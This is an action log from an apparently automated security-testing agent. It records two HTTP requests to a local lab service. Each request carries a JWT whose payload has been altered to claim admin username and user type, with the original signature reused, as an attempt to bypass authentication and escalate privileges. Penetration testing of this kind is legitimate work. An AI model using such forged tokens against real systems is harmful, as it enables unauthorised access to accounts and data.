# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"admin_type_username_admin","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MTAwMzIsInVzZXJfdHlwZSI6ImFkbWluIn0.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.aw5BKA.UZ4__SpUlTjsxuyxjcf3dtTzDrY"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"保持 session user_id=10032 一致，伪造 username=admin 且 user_type=admin","tool_name":"do_http_request"},{"identifier":"admin_type_username_test","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiYWRtaW4ifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.aw5BKA.UZ4__SpUlTjsxuyxjcf3dtTzDrY"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"只把 user_type 改为 admin，user_id 与 session 一致","tool_name":"do_http_request"}],"identifier":"forge_jwt_same_uid_admin_type"}
```

